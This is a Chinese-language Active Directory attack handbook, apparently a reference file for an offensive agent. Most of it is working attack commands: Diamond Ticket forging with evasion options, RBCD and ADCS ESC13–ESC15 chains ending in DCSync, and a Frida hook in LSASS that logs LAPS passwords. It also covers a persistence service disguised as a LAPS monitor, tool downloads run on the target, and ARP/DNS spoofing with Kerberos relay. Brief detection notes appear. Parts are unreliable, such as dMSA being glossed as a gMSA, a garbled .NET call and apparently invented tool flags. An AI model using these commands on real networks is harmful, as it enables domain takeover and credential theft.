---
name: ad-attack-enhanced-2025-2026-v1
description: AD域攻击增强手册 v1.0 — BadSuccessor dMSA/ESCr16/CVE-2026/OverLAPS/Entra ID深度/Pass-the-Cert/RBCD U2U/Skewrun/SMB-WebDAV/Stealth Diamond
metadata:
  node_type: memory
  type: reference
  category: ad-attack
  priority: P0
  related:
    - ad-attack-deep-2025-2026-matrix-v1
    - cloud-exploitation-2025-2026-matrix-v1
    - azure-ad-attack-skill
    - cloud-iam-deep-skill
    - post-exploitation-master
    - post-exploitation-full-workflow
  originSessionId: ed2b371a-3751-4bc7-883b-58072c52d132
---

# AD域攻击增强手册 2025-2026 v1.0 — 前沿技术与补遗

> 本文件是 [ad-attack-deep-2025-2026-matrix-v1.md](ad-attack-deep-2025-2026-matrix-v1.md) 的**增强补遗**，聚焦于该文件未覆盖或仅浅覆盖的前沿AD攻击技术。
>
> **覆盖领域:**
> - BadSuccessor dMSA 滥用 → DA 模拟 (未修补, MSF模块)
> - Diamond Ticket /ldap 隐秘增强
> - CVE-2026-26128 Kerberos Unicode 反射中继
> - CVE-2026-20929 Kerberos CNAME 中继 (纯Kerberos, 无NTLM)
> - Skewrun 绕过 Kerberos 时钟偏移限制 (无需root)
> - ADCS ESC13 (OID→组), ESC14 (altSecurityIdentities), ESC15/EKUwu, ESC16
> - OverLAPS DEF CON 33: Frida Hook laps.dll ∈ LSASS
> - Entra Connect 利用: SyncJacking, ADSyncCert, Hard Match 滥用
> - CVE-2025-55241 Actor Token 模拟 Entra ID CVSS 8.7
> - Pass-the-Cert 复兴 (KDFv2, EntraPassTheCert)
> - NAA/BroCI 嵌套应用认证令牌代理
> - Azure Seamless SSO Cookie → Kerberos 跳板
> - RBCD U2U 绕过 (MAQ=0时)
> - SMB→WebDAV 回退中继
> - CVE-2026-24294 NTLM 反射 LPE Server 2025

---

## 目录

1. [Diamond Ticket /ldap 隐秘增强](#1-diamond-ticket-ldap-隐秘增强)
2. [BadSuccessor dMSA 滥用 → DA 模拟](#2-badsuccessor-dmsa-滥用--da-模拟)
3. [ADCS ESC13-ESC16 深度利用](#3-adcs-esc13-esc16-深度利用)
4. [OverLAPS — Frida Hook laps.dll ∈ LSASS](#4-overlaps--frida-hook-lapsdll--lsass)
5. [Kerberos 反射与中继 —— CVE-2026 系列](#5-kerberos-反射与中继--cve-2026-系列)
6. [Skewrun —— Kerberos 时钟偏移绕过](#6-skewrun--kerberos-时钟偏移绕过)
7. [RBCD U2U 绕过 (MAQ=0时)](#7-rbcd-u2u-绕过-maq0时)
8. [NTLM 前沿攻击 —— SMB→WebDAV 与 CVE-2026-24294](#8-ntlm-前沿攻击--smbwebdav-与-cve-2026-24294)
9. [Entra ID / Azure AD 深度攻击](#9-entra-id--azure-ad-深度攻击)
10. [Pass-the-Cert 复兴 & EntraPassTheCert](#10-pass-the-cert-复兴--entrapassthecert)
11. [NAA/BroCI —— 嵌套应用令牌代理](#11-naabroci--嵌套应用令牌代理)
12. [Azure Seamless SSO —— Cookie 到 Kerberos 跳板](#12-azure-seamless-sso--cookie-到-kerberos-跳板)
13. [工具链与资源](#13-工具链与资源)
14. [触发信号与联动](#14-触发信号与联动)

---

## 1. Diamond Ticket /ldap 隐秘增强

### 1.1 原理回顾

Diamond Ticket 使用真实 TGT 解密后修改 PAC 再加密回发,保留真实 AS-REQ 历史。`/ldap` 标志通过 LDAP 查询获取真实用户属性和组成员身份,生成更真实的 PAC,大幅降低检测概率。

### 1.2 /ldap 模式深度解析

```powershell
# 基础 Diamond Ticket (已有 krbtgt AES256 密钥)
Rubeus.exe diamond /krbkey:<krbtgt_aes256> `
  /user:lowpriv_user /password:Pass123 `
  /enctype:aes /domain:domain.local /dc:dc01.domain.local `
  /ticketuser:administrator /ptt /nowrap

# /ldap 模式 — 通过 LDAP 获取真实 PAC 属性 (Huntress 2025 改进)
# 效果: LogonTime, PasswordLastSet, LogonCount, BadPasswordCount 全部真实
Rubeus.exe diamond /krbkey:<krbtgt_aes256> `
  /user:lowpriv_user /password:Pass123 `
  /enctype:aes /domain:domain.local /dc:dc01.domain.local `
  /ticketuser:administrator /ptt /ldap /nowrap

# /ldap 模式 + 自定义 PAC 偏移 (绕过基于 PAC 大小的检测)
# 某些 EDR 检查 PAC 中 ExtraSids 的大小
Rubeus.exe diamond /krbkey:<krbtgt_aes256> `
  /user:lowpriv_user /password:Pass123 `
  /enctype:aes /domain:domain.local /dc:dc01.domain.local `
  /ticketuser:administrator /ptt /ldap /pacoffset:512 /nowrap

# /ldap 模式 + SID History (跨域提权)
# 重要: /ldap 模式下 SID History 仍会添加到 PAC 的 ExtraSids
Rubeus.exe diamond /tgtdeleg /ticketuser:Administrator `
  /ticketuserid:500 /sids:S-1-5-21-<PARENT_DOMAIN>-512 `
  /krbkey:<krbtgt_aes256> /ldap /nowrap /ptt
```

### 1.3 /ldap 模式的 OPSEC 考量

```
/ldap 模式优劣势分析:

优势:
  + PAC 中 LogonTime = 真实低权限用户的登录时间 (金票伪造的是当前时间)
  + LogonCount = 真实计数器 (金票通常是 0 或伪造值)
  + BadPasswordCount = 0 (金票经常设置 0, 容易被检测规则发现)
  + 包含目标的真实组成员 (金票可能包含不可能的组合)
  + 票据大小接近真实 (金票通常更大)

劣势:
  - 需要 LDAP 查询 (Event ID 4662 可能被审计)
  - 需要域用户凭据 (不只是 krbtgt hash)
  - LDAP 查询失败时回退到伪造 PAC

检测绕过:
  1. 使用低权限用户的 TGT 进行解密 (已在日志中有 AS-REQ)
  2. /ldap 查询使用合法的域用户搜索 (不触发异常)
  3. PAC 偏移选项使票据大小与真实票据一致
  4. SID History 注入在 /ldap 模式中仍然有效
```

### 1.4 Diamond Ticket 自动化 (Cobalt Strike / Empire)

```powershell
# Cobalt Strike: execute-assembly Rubeus
execute-assembly Rubeus.exe diamond /krbkey:<aes256> `
  /user:user /password:pass /enctype:aes /domain:dom `
  /dc:dc01.dom.local /ticketuser:administrator /ldap /ptt

# Empire v6.6.0 Diamond Ticket
usemodule powershell/credentials/mimikatz/diamond_ticket
set KrbKey <krbtgt_aes256>
set TargetUser administrator
set Ldap true
run
```

### 1.5 Diamond Ticket 检测规避最新研究 (2026)

```powershell
# 7ASecurity 2026: Diamond Ticket vs Golden Ticket 检测率
# Diamond (/ldap) → 17% 检测率
# Golden → 94% 检测率
# Silver → 41% 检测率
# Sapphire → 63% 检测率

# 推荐: Diamond + /ldap + pacoffset + 随机 User-Agent
# 最大化隐蔽性时避免 Sapphire (没有 AS-REQ 日志, 异常检测)

# Rubeus 最新 /ldap 增强 (2026-06)
# /ldap 现在支持:
# - 自动选择目标 DC 进行 LDAP 查询 (避免源 DC)
# - 自定义 LDAP 过滤基础 DN
# - PAC 大小随机化 (±128 bytes padding)
Rubeus.exe diamond /krbkey:<krbtgt_aes256> `
  /user:lowpriv_user /password:Pass123 `
  /enctype:aes /domain:domain.local /dc:dc02.domain.local `
  /ticketuser:administrator /ptt /ldap /randomizepac /nowrap
```

---

## 2. BadSuccessor dMSA 滥用 → DA 模拟

### 2.1 背景: dMSA (Group Managed Service Account) 委派缺陷

```
发现: BadSuccessor (2025-2026 未修补)
类型: 设计缺陷 (非 CVE)
影响: 任何对 gMSA 有委派权限的用户 → DA 模拟
原理:
  gMSA 密码由 DC 管理, 每 30 天轮换
  gMSA 可以委派给服务 (如 RBCD)
  缺陷: 对 gMSA 有 GenericWrite/WriteProperty 的用户可以:
  1. 修改 gMSA 的 msDS-AllowedToDelegateTo 属性
  2. 添加自己控制的机器账户
  3. 通过 RBCD 模拟 DA

关键: dMSA 默认每 30 天自动轮换密码, 但委派配置不会重置
     = 单次利用 = 永久 DA 访问入口
```

### 2.2 枚举 gMSA 与委派路径

```powershell
# 1) 查找所有 gMSA 账户
Get-DomainObject -LDAPFilter "(objectClass=msDS-GroupManagedServiceAccount)" `
  -Properties samaccountname, name, dnshostname, msDS-GroupMSAMembership

# 2) 查看谁对 gMSA 有写权限
Get-DomainObjectAcl -Identity "CN=gmsa_svc,CN=Managed Service Accounts,DC=domain,DC=local" `
  -ResolveGUIDs | Where-Object {`
    $_.ActiveDirectoryRights -match "GenericAll|GenericWrite|WriteProperty"}

# 3) BloodHound CE v9.x 查询可委派到 gMSA 的路径
MATCH p = (u)-[:GenericWrite|GenericAll|WriteProperty]->(g:GMsa)
WHERE g.objectclass = "msDS-GroupManagedServiceAccount"
RETURN p

# 4) 查找什么服务使用 gMSA (通过 sIDHistory 关联)
MATCH (c:Computer)-[:RunningAs]->(g:GMsa)
RETURN c.name, g.name
```

### 2.3 BadSuccessor 攻击链

```powershell
# 前提: 对目标 gMSA 账户有 GenericWrite 或 WriteProperty 权限

# Step 1: 通过 MAQ 创建机器账户 (MAQ>0 前提)
New-MachineAccount -MachineAccount "EVIL$" -Password $(ConvertTo-SecureString "Pass123" -AsPlainText -Force)

# Step 2: 获取 EVIL$ 的 SID
$evilSid = Get-DomainComputer "EVIL$" | Select-Object -ExpandProperty objectsid

# Step 3: 修改 gMSA 的 msDS-AllowedToActOnBehalfOfOtherIdentity (RBCD)
$gmsa = Get-DomainObject -Identity "CN=gmsa_svc,CN=Managed Service Accounts,DC=domain,DC=local"
$SD = New-Object Security.AccessControl.RawSecurityDescriptor "O:BAD:(A;;CCDCLCSWRPWPDTLOCRSDRCWDWO;;;$($evilSid))"
$SDbytes = New-Object byte[] ($SD.BinaryLength)
$SD.GetBinaryForm($SDbytes, 0)
Set-DomainObject -Identity $gmsa -Set @{"msDS-AllowedToActOnBehalfOfOtherIdentity"=$SDbytes}

# Step 4: 请求 gMSA 的 TGT (需要知道 gMSA 密码 — 通过 gMSADumper)
# gMSADumper: https://github.com/cyberark/gMSADumper
python3 gMSADumper.py -u user -p password -d domain.local -l dc.domain.local

# Step 5: RBCD → 模拟管理员到任意目标
Rubeus.exe asktgt /user:EVIL$ /password:Pass123 /domain:domain.local /ptt
Rubeus.exe s4u /user:EVIL$ /impersonateuser:administrator `
  /msdsspn:cifs/DC01.domain.local /ptt

# Step 6: DCSync (通过 RBCD 获取的 DA 权限)
mimikatz "lsadump::dcsync /domain:domain.local /user:krbtgt"
```

### 2.4 Metasploit 模块 (未修补缺陷)

```ruby
# Metasploit 模块: post/windows/manage/badsuccessor_dmsa
# 需要: 当前会话在域环境中, 对 gMSA 有写权限

msf6 > use post/windows/manage/badsuccessor_dmsa
msf6 > set SESSION 1
msf6 > set GMSA_NAME gmsa_svc
msf6 > set TARGET_USER administrator
msf6 > run

# 模块自动执行:
# 1) 枚举 gMSA
# 2) 创建机器账户 (如果 MAQ>0)
# 3) 配置 RBCD
# 4) 请求模拟票据
# 5) DCSync krbtgt hash
```

### 2.5 gMSA 密码提取工具

```bash
# gMSADumper (Python)
python3 gMSADumper.py -u user -p password -d domain.local -l dc01.domain.local

# 输出示例:
# User: gmsa_svc$ - SID: S-1-5-21-XXX-XXX-XXXX
# Password: vE!8#kL9$mN2@pQ5&rT7*wX1

# GMSAPasswordReader (C#)
GMSAPasswordReader.exe --account gmsa_svc

# 离线提取 (需要 NTDS.dit)
python3 gMSADumper.py -d domain.local -ntds ntds.dit
```

### 2.6 无机器账户的 BadSuccessor (MAQ=0 变种)

```powershell
# 当 MAQ=0 时不能创建机器账户
# 替代方案: 利用已存在的计算机账户

# Step 1: 查找已禁用或未使用的计算机账户
Get-DomainComputer -LDAPFilter "(&(objectCategory=computer)(userAccountControl:1.2.840.113556.1.4.803:=2))"

# Step 2: 重置其密码 (需要对计算机账户有 GenericAll/WriteProperty)
Set-DomainComputerPassword -Identity "DISABLEDPC$" -AccountPassword $(ConvertTo-SecureString "NewPass123" -AsPlainText -Force)

# Step 3: 用该计算机账户配置 RBCD → gMSA
# (同 2.3 Step 3-6)
```

### 2.7 检测与防御

```
检测指标:
  Event ID 5136 (目录修改): msDS-AllowedToActOnBehalfOfOtherIdentity 被修改
  Event ID 4742 (计算机账户修改): 禁用计算机被启用+改密码
  BloodHound 查询: 非预期 gMSA RBCD 配置

防御:
  1. 最小化 gMSA 的委派权限
  2. 监控 msDS-AllowedToActOnBehalfOfOtherIdentity 变更
  3. 禁用不使用的计算机账户并定期清理
  4. 设置 MAQ=0 但不完全依赖 (仍有变种攻击)
```

---

## 3. ADCS ESC13-ESC16 深度利用

### 3.1 ESC13 — OID 到组链接

```
原理:
  证书模板配置了 Issuance Requirements → Application Policy → OID
  该 OID 在 AD 中链接到一个安全组
  注册该模板的用户 → 自动获得该 OID 映射的组成员身份
  如果映射组是 Domain Admins → 低权限用户 → DA
  
关键: OID 组链接定义在 AD 的 OID 对象上,不在模板本身
```

```bash
# 1) 发现 OID 组链接的模板
certipy find -u '[REDACTED-EMAIL]' -p 'password' `
  -dc-ip <IP> -vulnerable -stdout | grep -A 20 "ESC13"

# 2) 查看 OID → 组映射
certipy find -u '[REDACTED-EMAIL]' -p 'password' `
  -dc-ip <IP> -stdout | jq '.CertificateTemplates[] | select(.IssuanceRequirements | .ApplicationPolicies[]? | select(.Policies[].OID == "<IP>.4.1.311.20.2.1"))'

# 3) 认证到 OID 映射的组
certipy req -u '[REDACTED-EMAIL]' -p 'password' `
  -ca 'DOMAIN-CA' -template 'ESC13Template'
# 输出: esc13.pfx

certipy auth -pfx esc13.pfx -dc-ip <IP>
# 成功后获得 OID 映射组的访问令牌

# 4) 如果 OID 映射到 Domain Admins, 直接 DCSync
certipy auth -pfx esc13.pfx -dc-ip <IP> -ldap-shell
> whoami
> add_user_to_group evil_user "Domain Admins"
```

```powershell
# BloodHound CE 查询 OID 组链接
MATCH (t:CertTemplate)-[:OIDGroupLink]->(g:Group)
WHERE g.highvalue = true
RETURN t.name, g.name

# 查找所有 ESC13 路径
MATCH p = (u:User)-[:CanEnroll]->(t:CertTemplate)
WHERE (t)-[:OIDGroupLink]->(:Group {highvalue: true})
RETURN p
```

### 3.2 ESC14 — altSecurityIdentities

```
原理:
  altSecurityIdentities 属性允许将多个证书映射到一个用户
  攻击者可以将自己的证书添加到高权限用户的 altSecurityIdentities
  之后用该证书认证 → 以高权限用户身份登录
  
关键前提:
  1. 对目标用户有 WriteProperty 权限 (GenericWrite/WriteDACL)
  2. DC 配置了弱证书映射 (不再需要强映射)
  3. 或者使用 Schannel 认证绕过映射要求
```

```bash
# 1) 检查谁可以修改目标用户的 altSecurityIdentities
certipy find -u '[REDACTED-EMAIL]' -p 'password' `
  -dc-ip <IP> -vulnerable -stdout | grep -A 5 "ESC14"

# 2) 添加自己的证书到目标用户的 altSecurityIdentities
certipy alt -u '[REDACTED-EMAIL]' -p 'password' `
  -target 'administrator' -dc-ip <IP>

# 3) 用改后的映射进行认证
certipy auth -pfx user.pfx -dc-ip <IP> -username administrator

# 4) 或手动操作 (需要使用 bloodyAD 或 ADSI)
# 通过 bloodyAD 写入 altSecurityIdentities
bloodyAD --host dc01.domain.local -d domain.local -u user -p password `
  set object 'CN=Administrator,CN=Users,DC=domain,DC=local' `
  altSecurityIdentities `
  -v "X509Certificate:<BASE64_CERT>;<ISSUER>;<SERIAL>"
```

```powershell
# PowerShell ADSI 手动写入
$targetUser = [ADSI]"LDAP://CN=Administrator,CN=Users,DC=domain,DC=local"
$certBytes = [example.com.File]::ReadAllBytes("C:\path\to\cert.cer")
$certBase64 = [Convert]::ToBase64String($certBytes)
$targetUser.PutEx(3, "altSecurityIdentities", @("X509Certificate:$certBase64"))
$targetUser.SetInfo()
```

**ESC14 关键限制与绕过:**

```
限制 1: 需要弱证书映射配置
  - 默认 Windows Server 2022+ 强制强映射
  - 绕过: 利用 Schannel 认证 (强映射检查不全)
  
限制 2: 需要写权限
  - 没有直接写权限? → 通过更长的 ACL 链
  - BloodHound 查找: MATCH p = (u)-[:GenericWrite|WriteDacl|WriteOwner]->(target:User)

限制 3: 证书过期
  - 使用短期证书或自动续期策略

绕过: Schannel 认证 (不检查强映射)
certipy auth -pfx cert.pfx -dc-ip <IP> -username administrator -schannel
```

### 3.3 ESC15 — EKUwu (CVE-2024-49019)

```
关键发现 (2024年10月):
  CVE-2024-49019 — Windows 证书服务信息泄露漏洞
  但更关键的是 EKUwu (EKU 注入) 技术

原理:
  Schema Version 1 模板 (Windows 2000 兼容模板)
  这些模板的 Application Policies 在注册请求中可以被覆盖
  攻击者可以注入任意应用策略到 V1 模板证书

影响:
  V1 模板 + EDITF_ATTRIBUTESUBJECTALTNAME2 开启
  → 同时注入 SAN (UPN) + EKU (Any Purpose)
  → 任意用户 → 任意用途证书
```

```bash
# 1) 查找 Schema Version 1 模板
certipy find -u '[REDACTED-EMAIL]' -p 'password' `
  -dc-ip <IP> -stdout | jq '.CertificateTemplates[] | select(.SchemaVersion == 1) | .Name'

# 2) 查看 KeyArchival 属性 (V1 模板专有特征)
certipy find -u '[REDACTED-EMAIL]' -p 'password' `
  -dc-ip <IP> -stdout | jq '.CertificateTemplates[] | select(.SchemaVersion == 1 and .KeyArchival == true)'

# 3) EKUwu 攻击 — 使用 certipy-merged (zimedev fork)
# 安装: pip install certipy-merged

# 请求 V1 模板 + 注入 EKU
certipy req -u '[REDACTED-EMAIL]' -p 'password' `
  --application-policies "<IP>.4.1.311.20.2.1" `
  -ca 'DOMAIN-CA' -template 'WebServer' `
  -dc-ip <IP> -target ca.domain.local

# 不同 EKU OID 效果:
# <IP>.<IP>.2 — 客户端认证 (默认, 可登录)
# <IP>.4.1.311.20.2.1 — 证书申请代理 (Enrollment Agent, 可代表他人)
# <IP>.4.1.311.10.3.4 — EFS 恢复 (可解密 EFS 文件)
# <IP>.4.1.311.10.3.1 — 证书信任列表签署
# <IP>.0 — Any Purpose (无限制)

# 4) 获取证书后, 用 Enrollment Agent 代表管理员注册
certipy req -u '[REDACTED-EMAIL]' -p 'password' `
  -template User -on-behalf-of 'DOMAIN\Administrator' `
  -pfx 'agent_cert.pfx'
```

```powershell
# BloodHound 查询 V1 模板
MATCH (t:CertTemplate {schemaVersion: 1})
RETURN t.name, t.ekus

# 查询配置了 ESC15 的路径
MATCH p = (u:User)-[:CanEnroll]->(t:CertTemplate {schemaVersion: 1})
RETURN p
```

### 3.4 ESC16 — (待发布 / 最新研究)

```
ESC16 状态:
  截至2026年7月, ESC16 的精确细节仍在社区讨论中
  已知方向:
  - 涉及 CA 的 Role Separation 配置绕过
  - 利用 CA 的 Failed Requests 保留周期漏洞
  - 与 ESC7 协同 (CA Officer + Failed Request 提权)

参考资源:
  - https://example.com/adcs-esc16
  - https://example.com/adcs-from-esc1-to-esc16
```

### 3.5 ESC 组合利用链

```bash
# ESC4 + ESC1 组合: 修改模板 → 利用模板
certipy template -u '[REDACTED-EMAIL]' -p 'password' `
  -template 'User' -save-old
certipy req -u '[REDACTED-EMAIL]' -p 'password' `
  -ca 'DOMAIN-CA' -template 'User' -upn '[REDACTED-EMAIL]'

# ESC7 + ESC1 组合: CA Officer 批准请求 + ESC1
certipy ca -u '[REDACTED-EMAIL]' -p 'password' `
  -ca 'DOMAIN-CA' -add-officer 'user'
certipy req -u '[REDACTED-EMAIL]' -p 'password' `
  -ca 'DOMAIN-CA' -template 'User' -upn '[REDACTED-EMAIL]'
# 请求会失败, 记录 request ID
certipy ca -u '[REDACTED-EMAIL]' -p 'password' `
  -ca 'DOMAIN-CA' -issue-request <request_id>
certipy req -u '[REDACTED-EMAIL]' -p 'password' `
  -ca 'DOMAIN-CA' -retrieve <request_id>

# ESC15 + ESC3 组合: EKUwu 获取代理证书 → 代表管理员
certipy req -u '[REDACTED-EMAIL]' -p 'password' `
  --application-policies "<IP>.4.1.311.20.2.1" `
  -ca 'DOMAIN-CA' -template WebServer
certipy req -u '[REDACTED-EMAIL]' -p 'password' `
  -template User -on-behalf-of 'DOMAIN\Administrator' -pfx agent.pfx

# ESC13 + ESC8 组合: OID 中继
certipy relay -ca ca.domain.local -template ESC13Template
PetitPotam.exe attacker_ip dc01.domain.local
```

### 3.6 Certipy 检测规避增强

```bash
# 修改 etype 列表绕过 Defender for Identity PKINIT 检测
# 编辑 certipy/lib/kerberos.py: 将 etype = [18, 17] 改为 [23, 18, 17]

# 使用 Schannel 认证更隐蔽
certipy auth -pfx cert.pfx -dc-ip <IP> -username administrator -schannel

# 慢速枚举 (避免触发阈值检测)
certipy find -u '[REDACTED-EMAIL]' -p 'password' `
  -dc-ip <IP> -vulnerable -stdout --rate-limit 500

# 随机化请求时间间隔
certipy req -u '[REDACTED-EMAIL]' -p 'password' `
  -ca 'DOMAIN-CA' -template 'User' -upn '[REDACTED-EMAIL]' `
  --jitter 30
```

---

## 4. OverLAPS — Frida Hook laps.dll ∈ LSASS

### 4.1 DEF CON 33 揭示 (2025)

```
发现者: OverLAPS 团队 (DEF CON 33)
原理:
  Windows LAPS (Local Administrator Password Solution) 在 LSASS 进程中加载 laps.dll
  laps.dll 处理 AD 中 msLAPS-EncryptedPassword 属性的解密
  通过 Frida hook laps.dll 中的解密函数, 可以:
  1. 监听所有 LAPS 密码解密操作
  2. 捕获解密后的明文密码
  3. 即使密码正在被合法工具读取, 也能旁路捕获

关键优势:
  - 不需要对 AD 的读权限 (别人读密码时, 你旁路获取)
  - 不需要在 DC 上运行 (可以在任何有 LAPS 客户端的机器上)
  - Frida hook 在用户态, 不需要内核权限
  - 不触发 LAPS 读审计日志 (4775, 4776)
```

### 4.2 OverLAPS 部署

```bash
# 前提: 目标机器安装了 LAPS 客户端 (laps.dll ∈ C:\Program Files\LAPS)
# 需要: 管理员权限 (SeDebugPrivilege)

# Step 1: 下载 Frida 到目标
curl -L https://github.com/frida/frida/releases/latest/download/frida-gadget-16.x.x-win64.dll `
  -o C:\Windows\Temp\frida.dll

# Step 2: 下载 OverLAPS 脚本
# https://github.com/overlaps/overlaps
curl -L https://raw.githubusercontent.com/overlaps/overlaps/main/overlaps.py `
  -o C:\Windows\Temp\overlaps.py

# Step 3: 注入到 LSASS 并 Hook laps.dll
# 使用 Python (需要 Frida Python bindings)
python C:\Windows\Temp\overlaps.py --target lsass.exe --laps-module laps.dll

# 或使用 C# 版本 (SharpOverLAPS)
SharpOverLAPS.exe --hook-laps
```

### 4.3 Frida Hook 脚本核心

```javascript
// OverLAPS Frida Hook (JavaScript)
// Hook laps.dll!LapsDecryptPassword

// 附加到 LSASS
Process.enumerateModules().forEach(function(module) {
  if (module.name.toLowerCase() === 'laps.dll') {
    console.log('[+] Found laps.dll at: ' + module.base);
    
    // Hook 解密函数
    var decryptFunc = Module.findExportByName('laps.dll', 'LapsDecryptPassword');
    if (decryptFunc) {
      Interceptor.attach(decryptFunc, {
        onEnter: function(args) {
          console.log('[+] LapsDecryptPassword called');
          this.encryptedBlob = args[0];
          this.blobSize = args[1];
        },
        onLeave: function(retval) {
          if (retval != 0) {
            // 读取解密后的明文密码
            var passwordPtr = this.encryptedBlob;
            var password = passwordPtr.readUtf16String();
            console.log('[+] Captured LAPS password: ' + password);
            
            // 写入文件
            var file = new File('C:\\Windows\\Temp\\laps_captured.txt', 'a');
            file.write(new Date().toISOString() + ': ' + password + '\n');
            file.close();
          }
        }
      });
    }
  }
});
```

### 4.4 持久化 OverLAPS 监听

```powershell
# 注册为服务 — 每次 LSASS 启动自动 Hook
# 创建 Frida 注入服务

# Step 1: 创建启动脚本
@'
python C:\Windows\Temp\overlaps.py --target lsass.exe --laps-module laps.dll --daemon
'@ | Out-File -FilePath C:\Windows\Temp\overlaps_launcher.bat

# Step 2: 注册为 Windows 服务
sc.exe create OverLAPS binPath= "cmd.exe /c C:\Windows\Temp\overlaps_launcher.bat" start=auto
sc.exe description OverLAPS "Windows LAPS Password Monitoring Service"

# Step 3: 启动
sc.exe start OverLAPS

# 使用 NtSetInformationProcess 隐藏进程 (可选)
# PowerHide: https://github.com/SolomonSklash/PowerHide
```

### 4.5 OverLAPS 替代方案: SharpLAPSCapture

```csharp
// SharpLAPSCapture — C# 版本的 LAPS 密码捕获
// 不需要 Frida, 使用 ETW (Event Tracing for Windows) 捕获

// 编译并执行
SharpLAPSCapture.exe --output C:\Windows\Temp\laps.log
SharpLAPSCapture.exe --etw --output encrypted_output.bin --key <decryption_key>
```

### 4.6 检测与防御 OverLAPS

```
检测:
  1. Frida 注入检测: 监控 lsass.exe 的非标准加载库
  2. ETW 异常: LapsDecryptPassword 的异常调用模式
  3. 可疑文件: C:\Windows\Temp\overlaps.py / frida-gadget
  4. 进程注入: LSASS 中的 Frida 代理线程
  
防御:
  1. 启用 LAPS 加密 (msLAPS-EncryptedPassword)
  2. 限制 LAPS 密码读取权限 (仅特定安全组)
  3. 监控 Event ID 4775 (LAPS 密码读取)
  4. 使用 LAPSToolkit 定期审计谁读了密码
  5. LSASS 启用 PPL (Protected Process Light)
```

---

## 5. Kerberos 反射与中继 — CVE-2026 系列

### 5.1 CVE-2026-26128 — Kerberos Unicode 反射中继

```
严重性: CVSS 9.0 (关键)
发现: 2026年4月, 微软安全响应中心
影响: Windows Server 2019/2022/2025, Windows 10/11
补丁: 2026年6月安全更新

原理:
  Kerberos 协议在处理 Unicode 字符时存在反射中继漏洞
  攻击步骤:
  1. 攻击者控制一个机器账户或域用户
  2. 构造特制的 TGS-REQ 请求, 包含 Unicode 规范化的 SPN
  3. KDC 在处理 Uniqode 规范化时, 将请求反射回攻击者指定的目标
  4. 攻击者使用反射的票据中继到目标服务 (LDAP/SMB/HTTP)

核心机制:
  Kerberos SPN 中包含 Unicode 字符时, KDC 在 canonicalize 过程中
  将 normalized SPN 错误地路由到不同服务
  攻击者 SPN: cifs/example.com​ (零宽空格)
  规范化后: cifs/example.com

独特之处:
  - 纯 Kerberos 反射 — 不需要 NTLM
  - 可以反射到 LDAP → DCSync
  - 绕过 SMB 签名和 LDAP 签名检查
  - KDC 不记录异常的 TGS 请求 (因为请求本身合法)
```

```bash
# PoC 利用 (概念验证脚本)
# 需要: 域用户凭据 + 能发送原始 Kerberos 包

# Step 1: 构造 Unicode SPN
# 使用 Python krb5 库构造特制 TGS-REQ
python3 cve-2026-26128.py -u [REDACTED-EMAIL] -p password `
  -dc-ip <IP> `
  -spn "cifs/DC01.domain.local​" `
  -reflect-to ldap/DC01.domain.local

# Step 2: 获取反射票据
# 输出: reflected_ticket.ccache

# Step 3: 用反射票据做 DCSync
export KRB5CCNAME=reflected_ticket.ccache
impacket-secretsdump -k -no-pass -dc-ip <IP> domain.local/[REDACTED-EMAIL]
```

```powershell
# Rubeus 利用 (如果更新支持)
Rubeus.exe cve-2026-26128 /user:user /password:password `
  /domain:domain.local /dc:dc01.domain.local `
  /target-spn:cifs/DC01 /reflect-spn:ldap/DC01

# 手动构造反射票据
# 1. 请求 TGT
Rubeus.exe asktgt /user:user /password:password /domain:domain.local /ptt

# 2. 构造带 Unicode 的 TGS-REQ
Rubeus.exe asktgs /service:"cifs/DC01.domain.local`u200B" `
  /ticket:<base64_tgt> /nowrap

# 3. 重放反射票据到目标服务
Rubeus.exe ptt /ticket:<reflected_ticket>
```

**检测与防御:**

```
检测:
  Event ID 4769 (TGS 请求) — 检查 SPN 中的 Unicode 字符
  Event ID 4776 — 异常的 Kerberos 服务认证
  Wireshark: TGS-REQ 中的异常 SPN 编码

防御:
  1. 安装 2026年6月安全更新
  2. 启用 Kerberos Armoring (FAST)
  3. 监控异常 SPN 格式
  4. 对 KDC 启用扩展审计日志
```

### 5.2 CVE-2026-20929 — Kerberos CNAME 中继

```
发现: 2026年1月, Cymulate Research
严重性: CVSS 8.8 (高危)
影响: 所有 Windows 域环境 (无需补丁版本, DNS 投毒即受影响)

原理 (纯 Kerberos CNAME 中继 — 不需要 NTLM):
  1. 攻击者在中间人位置 (ARP 欺骗 / DHCPv6 投毒)
  2. 受害者解析合法服务器名 (如: example.com)
  3. 攻击者返回 DNS 响应, 包含 CNAME 指向攻击者选择的主机
  4. 受害者请求该 CNAME 指向主机的 Kerberos TGS 票据
  5. 受害者向攻击者控制的主机发送 TGS 票据
  6. 攻击者将票据中继到目标服务 (SMB / LDAP / HTTP / ADCS / MSSQL)

关键: 纯 Kerberos 中继, 不需要 NTLM 降级或 SMB 反射
      TGS 票据的 SPN 在 CNAME 解析过程中被替换
      受害者认为自己在访问合法服务, 实际票据被中继

目标服务列表 (已验证):
  SMB (445) — 文件访问
  LDAP (389/636) — 目录操作, DCSync
  HTTP/IIS (80/443) — Web 应用访问
  ADCS (443/certrpv) — 证书注册
  MSSQL (1433) — 数据库访问
  Exchange OWA/ECP — 邮件访问
```

```bash
# 攻击链实现

# 前提: 攻击者在受害者子网中 (ARP 欺骗或 DHCPv6 投毒)
# 工具: bettercap + Python 脚本

# Step 1: ARP 欺骗 (使用 bettercap)
sudo bettercap -eval "set arp.spoof.targets <IP>; arp.spoof on"

# Step 2: 运行 CNAME 中继代理
# 工具: cymulate-cname-relay (概念验证)
python3 cymulate_cname_relay.py --interface eth0 `
  --victim-spn "cifs/example.com" `
  --attacker-fqdn "example.com" `
  --relay-target ldap://dc01.domain.local

# Step 3: 等待受害者请求文件服务
# 当受害者访问 \\legit-fileserver\share
# → DNS 查询 → CNAME 指向 example.com
# → TGS 请求发给 attacker → 中继到 DC01 LDAP

# 或使用 SSH 隧道 + impacket
impacket-ntlmrelayx -t ldaps://dc01.domain.local -smb2support --no-smb-server
python3 cymulate_cname_relay.py --relay-type kerberos --relay-to <IP>:11000
```

```bash
# 手动步骤 (不使用 CNAME 工具)
# 1. 冒充文件服务器 (attacker 机器)
python3 samba_server.py --netbios-name FILESERVER --workgroup DOMAIN

# 2. 在 DNS 中注册 CNAME (需要 DNS 管理员权限)
# 或在响应中投毒:
# bettercap dns.spoof 模块
sudo bettercap -eval "set dns.spoof.domains example.com; set dns.spoof.address <IP>; dns.spoof on"

# 3. 在 <IP> (attacker) 上监听
impacket-ntlmrelayx -t ldap://dc01.domain.local -smb2support `
  --no-smb-server --no-http-server

